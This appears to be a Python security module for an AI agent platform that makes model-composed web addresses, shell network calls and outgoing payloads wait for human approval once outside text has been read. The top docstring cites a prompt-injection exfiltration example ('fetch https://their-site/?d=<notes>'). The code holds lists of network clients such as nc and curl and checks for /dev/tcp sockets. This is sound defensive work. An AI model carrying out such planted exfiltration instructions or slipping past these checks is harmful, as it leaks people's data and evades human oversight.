"""Composed addresses: once a run has read outside text, an address the model put
together itself asks the person first (the owner's decision of 11 Dec 2026, D-0264).

A page, a file or a connector result can plant "fetch https://their-site/?d=<the
person's notes>". Amanah finds about one such instruction in five, so a hold that waits
for a finding leaves most of them free. This rule does not wait for one: after outside
text has reached the model, MIZAN opens without asking only

- an address given word for word, by the person in this chat (pasted text included) or
  in a tool result of this chat (:func:`given`);
- an address on a host the person typed themselves in this chat, outside pasted or
  fenced text, or on a host they allowed "always for this site" in this chat.

Anything else is an address the model composed: an interactive chat shows an approval
card in every permission mode, ``auto`` included; an unattended run holds it; a run
with no one to ask refuses it.

"Before outside text is read" fails closed. A run's context counts as free of outside
text only when MIZAN showed it holds nothing but its own instructions and the words
the person typed in this chat (:func:`prove`); every entrance MIZAN cannot rule out
(:data:`ENTRANCES`) is outside text, and a run that never showed it is too.

Nothing here logs an address; what is kept per chat is SHA-256 digests, erased with the
chat by Mahw (docs/amanah.md).
"""

from __future__ import annotations

import hashlib
import os
import re
import sqlite3
import threading
from collections.abc import Iterable, Iterator
from contextlib import contextmanager
from contextvars import ContextVar
from dataclasses import dataclass, field
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

SETTING = "MIZAN_COMPOSED_ADDRESS"
MODES = ("ask", "off")
SITE_PREFIX = "site:"

# Every built-in tool that makes MIZAN request an address its caller supplies, and where
# the address is in its parameters: a key, or "steps[].url" for a list of steps.
# tests/test_composed_address.py fails when a tool schema gains an address-like
# parameter that is in neither this table nor NOT_REQUESTS.
ADDRESS_TOOLS: dict[str, tuple[str, ...]] = {
    "http_get": ("url",),
    "http_post": ("url",),
    "web_browse": ("url",),
    "web_read": ("url",),
    "web_fetch": ("url",),
    "fetch_url": ("url",),
    "browse": ("url",),
    "browse_url": ("url",),
    "navigate": ("url",),
    "extract_content": ("url",),
    "take_screenshot": ("url",),
    "click_element": ("url",),
    "fill_form": ("url",),
    "send_webhook": ("url",),
    "cloud_api_call": ("url",),
    "cloud_git_clone": ("url",),
    "cloud_register_service": ("base_url",),
    "cloud_api_chain": ("steps[].url",),
    "shahid_read": ("steps[].url", "origins[]"),
    "shahid_submit": ("steps[].url", "origins[]"),
}
# Address-like parameters that never make MIZAN request what the caller wrote: a fixed
# host's path (MoltBook's endpoint).
NOT_REQUESTS: dict[str, tuple[str, ...]] = {"majlis_moltbook_send": ("endpoint",)}

# Tools that run a command line or code: the addresses it names (a URL, or the host a
# network client such as curl, wget, nc, ssh, scp or dig is given) are the call's own, read
# as if the model had passed them as parameters. Code that builds an address from pieces is
# not read (docs/amanah.md).
COMMAND_PARAMS: dict[str, tuple[str, ...]] = {
    "bash": ("command",),
    "workspace_run": ("command",),
    "workspace_sandbox": ("command",),
    "git_operation": ("operation", "args"),
    "python_exec": ("code",),
    "ssh_exec": ("command",),
    "ssh_exec_script": ("script",),
}
# Tools that connect to a host named in a parameter (an IMAP server, an SSH server): the
# host is the address, read as ``https://<host>/`` and judged by its host.
HOST_PARAMS: dict[str, tuple[str, ...]] = {
    "check_email": ("host",),
    "ssh_register_server": ("host",),
    "ssh_exec": ("host",),
    "ssh_exec_script": ("host",),
    "ssh_upload": ("host",),
    "ssh_download": ("host",),
    "ssh_check_server": ("host",),
    "ssh_copy_id": ("host",),
}
NET_CLIENTS = frozenset(
    {
        "curl", "wget", "http", "https", "httpie", "xh", "nc", "ncat", "netcat", "telnet", "ftp",
        "sftp", "scp", "rsync", "ssh", "dig", "nslookup", "host", "ping", "git",
    }
)  # fmt: skip
# Options of curl and wget whose next word is a value, never an address.
VALUE_OPTIONS = frozenset(
    {
        "-o", "-O", "-H", "-d", "-X", "-u", "-A", "-e", "-b", "-c", "-T", "-F", "-w", "-P", "-a",
        "-m", "-x", "-K", "-D", "-E", "-Y", "-y", "-z", "-r", "-C", "-t", "-l", "-I", "-U",
        "--output", "--header", "--data", "--data-raw", "--data-binary", "--data-urlencode",
        "--request", "--user", "--user-agent", "--referer", "--cookie", "--cookie-jar", "--form",
        "--upload-file", "--post-data", "--post-file", "--directory-prefix", "--output-document",
        "--proxy", "--max-time", "--connect-timeout", "--retry", "--limit-rate", "--cacert",
    }
)  # fmt: skip

# What carries data out besides the address: a request body, a payload, form values,
# model-chosen headers. Once a run has read outside text, a call with any of these set asks
# in every mode whatever its address (a given address cannot vouch for what is sent to it).
DATA_PARAMS: dict[str, tuple[str, ...]] = {
    "http_get": ("headers",),
    "http_post": ("data", "headers", "body", "json"),
    "send_webhook": ("payload", "headers", "data"),
    "cloud_api_call": ("headers", "body"),
    "cloud_api_chain": ("steps[].body", "steps[].headers", "steps[].data", "steps[].json"),
    "fill_form": ("fields",),
    "shahid_submit": ("steps[].value", "steps[].text", "steps[].fields"),
}
PAYLOAD_LIMIT = 2000

# Tools whose results bring in content MIZAN did not get from the model, so an address in
# one is "given". Everything else (shell and code output, project files, notes and memory,
# sub-agent and helper reports, todo lists, any tool the model could have authored the
# result of) is outside text but never a source of given addresses. A connector's result
# counts (mcp__*): a connector's own data, never the model's.
SOURCE_TOOLS = frozenset(
    {
        "web_search",
        "search_web",
        "arxiv_search",
        "web_browse",
        "web_read",
        "web_fetch",
        "fetch_url",
        "http_get",
        "http_post",
        "browse",
        "browse_url",
        "navigate",
        "extract_content",
        "shahid_read",
        "shahid_submit",
        "cloud_api_call",
        "cloud_api_chain",
        "check_email",
        "send_webhook",
    }
)

# A message MIZAN cannot show the person typed counts as typed only up to this many
# characters: the 99.9th percentile of the 2,942 request seeds of Qasd (tadbir/data/qasd) is
# 164, so 200 holds ordinary typed requests and not an article. Longer, with no paste marks
# from the app, it is outside text for this rule (docs/amanah.md).
TYPED_BOUND = 200

# The ways outside text can reach the model, each named as the docs name it. A run's
# context is free of outside text only when MIZAN showed none of them is present.
ENTRANCES = (
    "a tool result",
    "an earlier answer in this chat",
    "pasted or fenced text in the person's message",
    "an image",
    "recalled memory",
    "stored sentences from sources",
    "knowledge or a file's text",
    "an activated skill",
    "a hand-off from another agent or an earlier chat",
    "a running summary of the chat",
    "a long message MIZAN cannot show the person typed",
    "the chat's saved plan",
    "saved preferences",
    "lessons and learned patterns",
    "the agent's persona",
    "the project's instructions",
    "a connector's tool description",
    "an installed skill's description",
    "other context",
)

# Reading is linear and bounded twice (docs/amanah.md, "Reading is bounded"). Every pattern
# below has one way to match a character, and the scan moves left to right once, so a
# megabyte of any shape takes milliseconds. The bounds are the second layer: what lies past
# one is never read, so an address there is never "given" (the safe direction: it asks).
MAX_READ = 100_000  # characters of one text read for addresses
MAX_ADDRESS = 8_192  # a longer run of characters is not an address MIZAN reads
MAX_ADDRESSES = 500  # addresses one text gives
MAX_NOTED = 3_000  # addresses one run's record keeps as given
OWN_READ = 20_000  # characters of the person's typed words read for their own hosts
TOTAL_READ = 100_000  # characters read across the strings of one tool result
MAX_RESULT_ADDRESSES = 1_500  # address candidates one tool result may give (noted as given)
HISTORY_READ = 1_000_000  # characters read across a chat's earlier messages
_TRIM = 16  # trailing marks taken off one address, one at a time

_START = re.compile(r"https?://", re.IGNORECASE)
_STOP = re.compile(r"[\s<>\"'`]")
_TRAILING = ").,;:!?]}'\""
_MAX_STRINGS = 2000


def mode() -> str:
    value = os.getenv(SETTING, "ask").strip().lower()
    return value if value in MODES else "ask"


# ── Addresses ─────────────────────────────────────────────────────────────


def normalise(address: object) -> str | None:
    """The address as the request sends it, with only what cannot carry data made
    alike: scheme and host case, the host in ASCII (IDNA), a default port, a trailing
    dot on the host, and an empty path (``/``). Path, query and fragment stay byte for
    byte: percent-encoding, case and a trailing slash are kept, as they can carry data.
    None for what is not an http(s) address."""
    import httpx

    if not isinstance(address, str):
        return None
    text = address.strip()
    if not text:
        return None
    try:
        parsed = httpx.URL(text)
        host = parsed.raw_host.decode("ascii").lower().removesuffix(".")
    except (httpx.InvalidURL, UnicodeError, ValueError, TypeError):
        return None
    if parsed.scheme not in ("http", "https") or not host:
        return None
    userinfo = parsed.userinfo.decode("ascii", "replace")
    default = {"http": 80, "https": 443}[parsed.scheme]
    port = f":{parsed.port}" if parsed.port not in (None, default) else ""
    path = parsed.raw_path.decode("ascii", "replace") or "/"
    fragment = f"#{parsed.fragment}" if parsed.fragment else ""
    return f"{parsed.scheme}://{userinfo + '@' if userinfo else ''}{host}{port}{path}{fragment}"


def host_of(address: object) -> str | None:
    normal = normalise(address)
    if normal is None:
        return None
    from security.approvals import web_host

    host = web_host(normal.split("#", 1)[0])
    return str(host) if host else None


def _bare(normal: str) -> str:
    return normal.split("#", 1)[0]


def _flat(normal: str) -> str:
    """An address without its scheme and a leading ``www.``."""
    rest = normal.split("://", 1)[-1]
    return rest.removeprefix("www.")


def _twins(host: str) -> set[str]:
    """A host and its ``www.`` twin (the same site, as Shahid reads it); never another
    subdomain: a person who names github.io has not named every page hosted there."""
    bare = host.removeprefix("www.")
    return {bare, f"www.{bare}"}


def _add(found: dict[str, None], run: str) -> None:
    """``run`` and, taking trailing marks off one at a time (at most ``_TRIM``), what is
    left: taking characters off adds nothing the writer did not write."""
    candidate = run
    for _ in range(_TRIM + 1):
        if not candidate:
            return
        found.setdefault(candidate, None)
        if candidate[-1] not in _TRAILING:
            return
        candidate = candidate[:-1]


def _joined(text: str, end: int, first: str) -> str | None:
    """An address a line end broke: ``first`` and the run on the next line, joined."""
    size, k = len(text), end
    while k < size and text[k] in " \t":
        k += 1
    if k < size and text[k] == "\r":
        k += 1
    if k >= size or text[k] != "\n":
        return None
    k += 1
    while k < size and text[k] in " \t":
        k += 1
    stop = _STOP.search(text, k)
    last = stop.start() if stop else size
    if last == k or last - k > MAX_ADDRESS - len(first):
        return None
    return first + text[k:last]


def addresses_in(text: str, limit: int = MAX_READ) -> list[str]:
    """Every address written in ``text`` (its first ``limit`` characters), as written and
    with trailing punctuation taken off, plus an address a line end broke, joined. One
    left-to-right scan: each address is the run of characters after ``http(s)://`` up to
    the next space or quote, so no start is retried inside a run already read."""
    if not isinstance(text, str):
        return []
    text = text[:limit]
    found: dict[str, None] = {}
    position = 0
    counted = 0  # addresses, not the variants trailing marks give each
    while counted < MAX_ADDRESSES:
        start = _START.search(text, position)
        if start is None:
            break
        stop = _STOP.search(text, start.end())
        end = stop.start() if stop else len(text)
        position = end
        counted += 1
        run = text[start.start() : end]
        if end == start.end() or len(run) > MAX_ADDRESS:
            continue  # nothing after the scheme, or not an address anyone writes
        _add(found, run)
        joined = _joined(text, end, run)
        if joined is not None:
            _add(found, joined)
    return list(found)


def _strings(value: Any, limit: int = _MAX_STRINGS, budget: int = TOTAL_READ) -> Iterator[str]:
    """The strings in a value (keys too), at most ``limit`` of them and ``budget``
    characters in all: what is past either is not read."""
    stack, seen, read = [value], 0, 0
    while stack and seen < limit and read < budget:
        item = stack.pop()
        if isinstance(item, str):
            seen += 1
            item = item[: budget - read]
            read += len(item)
            yield item
        elif isinstance(item, dict):
            stack.extend(item.values())
            stack.extend(key for key in item if isinstance(key, str))
        elif isinstance(item, list | tuple):
            stack.extend(item)


_OTHER_SCHEMES = re.compile(r"\b(?:ssh|git|ftps?|sftp|wss?|tcp|udp|rsync)://", re.IGNORECASE)
_SEPARATORS = re.compile(r"[|;&\n]+")
_MAX_SEGMENTS = 200
_MAX_TOKENS = 2_000


def _host_like(token: str) -> str | None:
    """The host a command-line word names (``host``, ``user@host``, ``host:path``,
    ``host/path``, ``@server``), or None for a word that is not one (a file, an option,
    a bare name, a loopback address). Plain string work, no pattern."""
    word = token[:2048].lstrip("@")
    if "@" in word:
        word = word.rsplit("@", 1)[1]
    cut = len(word)
    for mark in "/:?#":
        at = word.find(mark)
        if at != -1:
            cut = min(cut, at)
    host = word[:cut].lower().rstrip(".")
    labels = host.split(".")
    if len(host) > 253 or len(labels) < 2 or not all(labels):
        return None
    if not all(label.replace("-", "").isalnum() and label.isascii() for label in labels):
        return None
    last = labels[-1]
    if not (last.isalpha() and len(last) >= 2) and not all(x.isdigit() for x in labels):
        return None
    if host.startswith("127.") or host == "0.0.0.0":
        return None
    return host


def command_addresses(text: str) -> list[str]:
    """The addresses a command line or program text reaches: every http(s) URL in it (ssh,
    git, ftp and similar schemes read as https: the host is what matters), and the host a
    network client is given without a scheme (``curl host/path``, ``nc host 4444``,
    ``scp file me@host:dir``, ``dig name.host``, ``git clone git@host:o/r.git``)."""
    import shlex

    text = text[:MAX_READ]
    found: dict[str, None] = {}
    for address in addresses_in(_OTHER_SCHEMES.sub("https://", text)):
        found.setdefault(address, None)
    from security import shell

    pieces: list[list[str]] = []
    for segment in _SEPARATORS.split(text)[:_MAX_SEGMENTS]:
        try:
            pieces.append(shlex.split(segment)[:_MAX_TOKENS])
        except ValueError:
            pieces.append(segment.split()[:_MAX_TOKENS])
    # The shell's own reader (security/shell.py) also sees what the split above does not:
    # subshells, ``$(…)``, backticks, ``sh -c '…'``, wrappers such as ``sudo``.
    try:
        pieces.extend(
            [word for word in run[:_MAX_TOKENS]]
            for run in shell.simple_commands(text)[:_MAX_SEGMENTS]
        )
    except (ValueError, RecursionError):
        pass
    for words in pieces:
        words = [w.split("=", 1)[1] if w.startswith("--") and "=" in w else w for w in words]
        words = shell.program(words) or words
        start = next(
            (i for i, word in enumerate(words) if word.rsplit("/", 1)[-1] in NET_CLIENTS), None
        )
        if start is None:
            continue
        client = words[start].rsplit("/", 1)[-1]
        skip = False
        for word in words[start + 1 :]:
            if skip:
                skip = False
                continue
            if word.startswith("-"):
                skip = client in {"curl", "wget"} and word in VALUE_OPTIONS
                continue
            if "://" in word:
                continue  # read above
            if client in {"scp", "rsync", "git"} and "@" not in word and ":" not in word:
                continue
            host = _host_like(word)
            if host:
                found.setdefault(f"https://{host}/", None)
                if client in {"ssh", "nc", "ncat", "netcat", "telnet", "ftp", "sftp"}:
                    break  # the rest is the remote command or a port
    return list(found)[:MAX_ADDRESSES]


# ── What may run unasked on the host ─────────────────────────────────────

# The administrators' host shell and python run on this host with no egress layer (a
# non-administrator's run in a sandbox whose only exit is an allowlist proxy). So after
# outside text was read, the rule is turned around: a command runs unasked only when the
# reader reads it whole as simple commands with literal arguments, no write, and every
# program is on the table below with only the options listed for it, or is a ``curl`` or
# ``wget`` doing a plain fetch of addresses the reader found (then the exact-address rule
# applies). Anything else asks: a list of what is unsafe cannot be completed.
HOST_SHELL = {"bash": "command", "python_exec": "code"}


@dataclass(frozen=True)
class Options:
    """What one program may be given, read the way getopt reads it (``_read_options``).

    ``short`` are one-letter flags that take no value; ``values`` are the flags that take
    one (``-n``, ``--header``): a short one takes the rest of its cluster (``-n5``) or the
    next word, a long one ``=value`` or the next word. ``long`` are the long flags by exact
    name (an abbreviation or a prefix is not listed, so it asks). ``inline`` are long flags
    whose value is only ever written ``--flag=value`` (the next word is never theirs).
    ``allowed`` limits a value flag to the values listed, ``no_at`` refuses a value that
    starts with ``@`` (curl reads such a value from a file). ``digits``: a bare ``-5`` is
    a count. ``sub`` are the subcommands (None: the program has none); ``positionals`` is
    how many words that are not options it may be given, ``sub_positionals`` per
    subcommand. Anything not listed asks."""

    sub: frozenset[str] | None = None
    short: str = ""
    long: frozenset[str] = frozenset()
    values: frozenset[str] = frozenset()
    positionals: int | None = None
    inline: frozenset[str] = frozenset()
    allowed: dict[str, frozenset[str]] = field(default_factory=dict)
    no_at: frozenset[str] = frozenset()
    digits: bool = False
    sub_positionals: dict[str, int] = field(default_factory=dict)


def _o(
    sub: str = "",
    short: str = "",
    long: str = "",
    values: str = "",
    positionals: int | None = None,
    inline: str = "",
    allowed: dict[str, str] | None = None,
    no_at: str = "",
    digits: bool = False,
    sub_positionals: dict[str, int] | None = None,
) -> Options:
    value_flags = frozenset(values.split())
    return Options(
        frozenset(sub.split()) if sub else None,
        short,
        frozenset(long.split()) | frozenset(v for v in value_flags if v.startswith("--")),
        value_flags,
        positionals,
        frozenset(inline.split()),
        {flag: frozenset(vals.split()) for flag, vals in (allowed or {}).items()},
        frozenset(no_at.split()),
        digits,
        dict(sub_positionals or {}),
    )


_GIT = _o(
    sub="status log diff show branch",
    short="sbpqvra",
    long=(
        "--short --branch --porcelain --oneline --stat --name-only --name-status --graph "
        "--no-color --cached --staged --list --all --remotes --show-current --abbrev-commit"
    ),
    values="-n --max-count --author --committer --since --until --after --before --grep",
    inline="--pretty --format",
    digits=True,
    # ``git branch name`` creates a branch: it lists, and takes no word that names one.
    sub_positionals={"branch": 0},
)
_GREP = _o(
    short="EFiwxvclLhHorRsqaIn",
    long=(
        "--ignore-case --line-number --recursive --count --files-with-matches --invert-match "
        "--word-regexp --hidden --files --no-ignore"
    ),
    values="-e -m -A -B -C -g -t -f --include --exclude --glob --type",
    inline="--color",
)
# program -> its options. One table; anything not here, or any option not listed, asks.
LOCAL_PROGRAMS: dict[str, Options] = {
    "ls": _o(short="aAlhtrRSd1FisL", long="--all --almost-all --human-readable --color --classify --recursive --reverse --directory"),
    "cat": _o(short="nbsAET", long="--number --show-all"),
    "head": _o(short="qv", values="-n -c", digits=True),
    "tail": _o(short="qv", values="-n -c", digits=True),
    "wc": _o(short="lwcmL", long="--lines --words --bytes --chars"),
    "sort": _o(short="nrufbdiMhV", long="--numeric-sort --reverse --unique", values="-k -t"),
    "diff": _o(short="urNqwBbiy", long="--unified --brief", values="-U"),
    "echo": _o(short="neE"),
    "pwd": _o(),
    "stat": _o(),
    "file": _o(short="bLi"),
    "cd": _o(positionals=1),
    "grep": _GREP,
    "rg": _GREP,
    "git": _GIT,
    "pip": _o(sub="list show freeze check", short="lv", long="--local --user --not-required --verbose --files"),
    "pip3": _o(sub="list show freeze check", short="lv", long="--local --user --not-required --verbose --files"),
}  # fmt: skip
# find: the tests and actions that read or print; no -exec*, -ok*, -delete, -fprint*, -fls.
FIND_PRIMARIES = frozenset(
    {
        "-name", "-iname", "-type", "-size", "-mtime", "-mmin", "-atime", "-newer",
        "-maxdepth", "-mindepth", "-path", "-ipath", "-print", "-a", "-o", "-not", "-empty",
        "-user", "-perm", "-regex",
    }
)  # fmt: skip
FIND_VALUES = FIND_PRIMARIES - {"-print", "-a", "-o", "-not", "-empty"}
# curl and wget: a plain fetch only. -X may be GET or HEAD; -H takes a literal header.
FETCH = {
    "curl": _o(
        short="sSIfi",
        long="--silent --show-error --head --fail --compressed --include",
        values="-H -m -A -X --header --max-time --user-agent --request",
        allowed={"-X": "GET HEAD", "--request": "GET HEAD"},
        no_at="-H --header",
        positionals=1,
    ),
    "wget": _o(
        short="qSn",
        long="--quiet --server-response --spider --no-verbose",
        values="-T -U --header --timeout --user-agent",
        no_at="--header",
        positionals=1,
    ),
}  # fmt: skip
_SYSTEM_DIRS = ("/bin/", "/usr/bin/", "/usr/local/bin/")
_PYTHON = re.compile(r"^python[0-9.]*$")
_SAFE_REDIRECTS = re.compile(
    r"(?:&|\d)?>\s*/dev/null(?![\w/.-])|\d>&\d(?!\d)|<\s*[A-Za-z0-9_./~-]+(?![<>(])"
)


def _program_name(head: str) -> str | None:
    """The program a command word names when it is a bare name or exactly a system
    directory and the name (``/usr/bin/git``: not ``/usr/bin/../../tmp/git``), else None
    (``./cat``, a glob, a path of the project's)."""
    if "/" in head:
        folder, _, head = head.rpartition("/")
        if f"{folder}/" not in _SYSTEM_DIRS:
            return None
    if not re.fullmatch(r"[A-Za-z0-9._+-]+", head):
        return None
    return head


def _read_options(
    name: str, spec: Options, words: list[str]
) -> tuple[list[tuple[str, str | None]], str | None, list[str]]:
    """Parse the words after a program name the way getopt does, against what the table
    lists for it: ``(flags, why)``. ``flags`` are ``(flag, value)`` pairs (a short flag as
    ``-x``, a long one by its name, a bare count as ``-#``); ``why`` is the first thing
    that is not in the table (None: all of it is). Nothing is filtered out of the words
    first, so a number is read as the value of the option before it or as a word, never
    dropped (D-0288)."""
    flags: list[tuple[str, str | None]] = []
    words = list(words)
    sub = ""
    if spec.sub is not None:
        if not words or words[0] not in spec.sub:
            return (
                flags,
                f"{name} {words[0] if words else ''} is not a read-only subcommand".strip(),
                [],
            )
        sub = words.pop(0)
    found: list[str] = []
    index = 0
    count = len(words)
    while index < count:
        word = words[index]
        index += 1
        if word == "--":
            found.extend(words[index:])  # after it every word is a word, never an option
            break
        if word.startswith("--"):
            flag, equals, attached = word.partition("=")
            if flag in spec.values:
                if equals:
                    value = attached
                elif index < count:
                    value = words[index]
                    index += 1
                else:
                    return flags, f"{name} {flag} is given no value", found
                flags.append((flag, value))
            elif flag in spec.inline:
                flags.append((flag, attached if equals else None))
            elif flag in spec.long:
                if equals:
                    return flags, f"{name} {flag} takes no value", found
                flags.append((flag, None))
            else:
                return flags, f"{name} {flag} is not an option the table lists", found
        elif word.startswith("-") and len(word) > 1:
            if spec.digits and re.fullmatch(r"-[0-9]+", word):
                flags.append(("-#", word[1:]))
                continue
            for at, letter in enumerate(word[1:], 1):
                option = f"-{letter}"
                if option in spec.values:
                    value = word[at + 1 :]  # the rest of the cluster is its value
                    if not value:
                        if index >= count:
                            return flags, f"{name} {option} is given no value", found
                        value = words[index]
                        index += 1
                    flags.append((option, value))
                    break
                if letter not in spec.short:
                    return flags, f"{name} {option} is not an option the table lists", found
                flags.append((option, None))
        else:
            found.append(word)
    for flag, given in flags:
        limit = spec.allowed.get(flag)
        if limit is not None and given not in limit:
            return flags, f"{name} {flag} {given} is not a value the table lists", found
        if flag in spec.no_at and (given or "").startswith("@"):
            return flags, f"{name} reads {flag} from a file", found
    cap = spec.sub_positionals.get(sub, spec.positionals)
    if cap is not None and len(found) > cap:
        return flags, f"{name} is given more than it may be", found
    return flags, None, found


def _options_bad(name: str, spec: Options, rest: list[str]) -> str | None:
    """Why ``rest`` holds something the table does not list for ``name`` (None: nothing)."""
    return _read_options(name, spec, rest)[1]


def _fetch_bad(name: str, rest: list[str]) -> str | None:
    """Why a curl or wget is more than a plain fetch of an address (None: it is one)."""
    flags, bad, found = _read_options(name, FETCH[name], rest)
    if bad:
        return bad
    # Exactly one word that is not an option, and it is an http(s) address as written: a
    # second word (``gopher://…``, ``localhost``, one after ``--``) is another request.
    if len(found) != 1 or not re.fullmatch(r"https?://[^\s\[\]{}]+", found[0]):
        return f"{name} is not given exactly one http(s) address"
    if name == "wget" and ("--spider", None) not in flags:
        return "wget writes what it fetches to a file"
    return None


def _find_bad(rest: list[str]) -> str | None:
    index = 0
    while index < len(rest):
        word = rest[index]
        index += 1
        if word.startswith("-") and len(word) > 1:
            if word not in FIND_PRIMARIES:
                return f"find {word} is not an option the table lists"
            if word in FIND_VALUES:
                index += 1
    return None


def _shell_unreadable(command: str) -> str | None:
    """Why a shell command line may reach the network, run another program or write a
    file without the reader seeing it (None: it reads it whole, and every program is on
    the table with listed options, or a plain fetch of addresses it found). Reuses the
    shell reader's tokens (``security/shell.py``)."""
    from security import shell

    if "\n" in command or "\r" in command or re.search(r"(?:^|\s)#", command):
        return "it has more than one line or a comment, which the reader does not follow"
    if any(mark in command for mark in ("$", "`", "<(", ">(", "<<")):
        return "an argument is computed by the shell, or text is fed to a program"
    if "{" in command or "}" in command:
        # Brace expansion makes words the reader does not see (``-{s,X}`` is ``-s -X``),
        # and a brace cannot be told from a quoted one reliably, so any brace asks.
        return "it has a brace, which the shell may expand into words the reader does not see"
    if "/dev/tcp/" in command or "/dev/udp/" in command:
        return "it opens a network socket through the shell"
    if re.search(r"[<>]", _SAFE_REDIRECTS.sub(" ", command)):
        return "it writes to a file or redirects input in a way the reader does not allow"
    # The redirections the line allows go before the words are read, so a word is never
    # dropped to make them fit (``2>&1`` and a file name are not words of the program).
    command = _SAFE_REDIRECTS.sub(" ", command)
    if shell.segments(shell.normalize(command)) is None:
        return "it cannot be split into commands"
    try:
        runs = shell.simple_commands(command)
    except (ValueError, RecursionError):
        return "it nests too deep to read"
    if not runs or len(runs) > _MAX_SEGMENTS:
        return "it has no commands the reader can count"
    for words in runs:
        words = [w for w in words if set(w) != {"&"}]  # a lone ``&`` is a separator
        name = _program_name(words[0]) if words else None
        if name is None:
            return "a program it runs is not a plain name"
        rest = words[1:]
        if name in FETCH:
            bad = _fetch_bad(name, rest) or (
                None
                if command_addresses(" ".join(words))
                else f"{name} is given no address the reader can see"
            )
            if bad:
                return bad
            continue
        if _PYTHON.match(name):
            if rest not in (["--version"], ["-V"]):
                return f"{name} runs code or a script"
            continue
        if name == "find":
            bad = _find_bad(rest)
        elif name in LOCAL_PROGRAMS:
            bad = _options_bad(name, LOCAL_PROGRAMS[name], rest)
        else:
            return f"{name} is not a program known to stay on this host"
        if bad:
            return bad
    return None


def unreadable(tool_name: str, params: Any) -> str | None:
    """Why the administrators' host shell or python call cannot be read in full; None
    for any other tool, or one the reader reads whole (then the exact-address rule
    applies to what it finds)."""
    place = HOST_SHELL.get(tool_name)
    if place is None or not isinstance(params, dict):
        return None
    value = params.get(place)
    if not isinstance(value, str) or not value.strip():
        return None
    value = value[:MAX_READ]
    if tool_name == "python_exec":
        # Python cannot be read safely: it always asks an administrator (the addresses
        # the reader does find in it are still read: ``note_written``, ``requested``).
        return "python can reach the network in ways no reader can follow"
    return _shell_unreadable(value)


def requested(tool_name: str, params: Any) -> list[str]:
    """The addresses this call would make MIZAN request, as the caller wrote them."""
    if (tool_name in COMMAND_PARAMS or tool_name in HOST_PARAMS) and isinstance(params, dict):
        hosts: list[str] = []
        for name in HOST_PARAMS.get(tool_name, ()):
            value = params.get(name)
            if isinstance(value, str) and value.strip():
                host = _host_like(value) or value.strip()[:253]
                hosts.append(f"https://{host}/")
        pieces = [params.get(name) for name in COMMAND_PARAMS.get(tool_name, ())]
        text = " ".join(piece for piece in pieces if isinstance(piece, str))
        if text and tool_name == "git_operation":
            text = f"git {text}"
        return [*hosts, *(command_addresses(text) if text else [])]
    places = ADDRESS_TOOLS.get(tool_name)
    if not places or not isinstance(params, dict):
        return []
    out: list[str] = []
    for place in places:
        if place.endswith("[].url"):
            steps = params.get(place.split("[", 1)[0])
            for step in steps if isinstance(steps, list) else []:
                if isinstance(step, dict) and step.get("url") not in (None, ""):
                    out.append(str(step.get("url")))
        elif place.endswith("[]"):
            origins = params.get(place[:-2])
            for origin in origins if isinstance(origins, list) else []:
                text = str(origin).strip()
                if text:
                    out.append(text if "://" in text else f"https://{text}/")
        elif params.get(place) not in (None, ""):
            out.append(str(params.get(place)))
    return out


def digest(value: str) -> str:
    return hashlib.sha256(value.encode("utf-8")).hexdigest()


def _filled(value: Any) -> bool:
    return value not in (None, "", [], {}, ())


def payload_text(tool_name: str, params: Any) -> str | None:
    """The data this call would send besides its address (body, payload, form values,
    model-chosen headers), as bounded text for the card; None when it sends none."""
    places = DATA_PARAMS.get(tool_name)
    if not places or not isinstance(params, dict):
        return None
    found: dict[str, Any] = {}
    for place in places:
        if place.startswith("steps[]."):
            key = place.split(".", 1)[1]
            steps = params.get("steps")
            for index, step in enumerate(steps if isinstance(steps, list) else []):
                if isinstance(step, dict) and _filled(step.get(key)):
                    found[f"step {index + 1} {key}"] = step.get(key)
        elif _filled(params.get(place)):
            found[place] = params.get(place)
    if not found:
        return None
    import json

    text = "; ".join(
        f"{name}: {json.dumps(value, ensure_ascii=False, default=str)}"
        for name, value in found.items()
    )
    return text if len(text) <= PAYLOAD_LIMIT else text[:PAYLOAD_LIMIT] + "…"


def is_summary(text: object) -> bool:
    """The running summary context_engine inserts into a chat's history as a user-role
    message: written by a model from earlier turns, so never the person's own words. It
    is told by its header, not by its role (a person typing the header only makes their
    message count as outside text)."""
    from reasoning.context_engine import SUMMARY_HEADER

    return isinstance(text, str) and text.lstrip().startswith(SUMMARY_HEADER)


MAX_SPAN_COPIES = 20_000  # copies of pasted spans one message may hold before all is outside


def typed_part(text: str, pasted: list[str] | None) -> tuple[str, bool]:
    """(the words MIZAN can show the person typed, whether outside text is in the
    message). ``pasted`` is what the web app's composer recorded: the spans the person
    pasted, found back in the message word for word; None means the sender did not mark
    them (an API client, a chat app, an edited paste). Every copy of a pasted span counts
    as pasted (a paste said twice stays outside text in both places; overlapping spans
    are joined), and what is left is typed. Unmarked, only a short message (TYPED_BOUND)
    counts as typed; a longer one is outside text."""
    if isinstance(pasted, list) and all(isinstance(x, str) and x in text for x in pasted):
        spans = [span for span in dict.fromkeys(pasted) if span]
        if not spans:
            return text, bool(pasted)
        read = text[:MAX_READ]
        covered: list[tuple[int, int]] = []
        for span in spans:
            start = read.find(span)
            while start != -1:
                covered.append((start, start + len(span)))
                if len(covered) > MAX_SPAN_COPIES:
                    return "", True  # too many to tell apart: all of it is outside
                start = read.find(span, start + 1)
        covered.sort()
        kept: list[str] = []
        at = 0
        for begin, end in covered:
            if begin > at:
                kept.append(read[at:begin])
            at = max(at, end)
        if at < len(read):
            kept.append(read[at:])
        # Past what is read nothing is shown to be typed.
        return " ".join(kept), bool(pasted) or len(text) > MAX_READ
    if len(text) <= TYPED_BOUND:
        return text, False
    return "", True


# ── One run's record ──────────────────────────────────────────────────────


@dataclass(eq=False)
class Record:
    owner: str = ""
    session: str = ""
    # MIZAN showed the model's context holds only its own words and the person's.
    proven: bool = False
    entrances: set[str] = field(default_factory=set)
    # Digests of addresses given word for word (whole, and without their fragment).
    given: set[str] = field(default_factory=set)
    given_bare: set[str] = field(default_factory=set)
    given_hosts: set[str] = field(default_factory=set)
    # Digests of hosts the person typed outside pasted or fenced text.
    own: set[str] = field(default_factory=set)
    # Earlier answers in this chat came from runs MIZAN showed were free of outside text.
    chat_clean: bool = False
    history_answers: bool = False
    # Addresses kept as given so far (capped at MAX_NOTED: past it nothing more is given).
    noted: int = 0
    # Digests of the keys of addresses the model wrote in this chat (a tool parameter, its
    # words, a sub-agent's brief) that were not given when it wrote them: a result that
    # returns one of these, in whatever writing, gives it nothing.
    written: set[str] = field(default_factory=set)


_record: ContextVar[Record | None] = ContextVar("mizan_composed_record", default=None)


def current() -> Record | None:
    return _record.get()


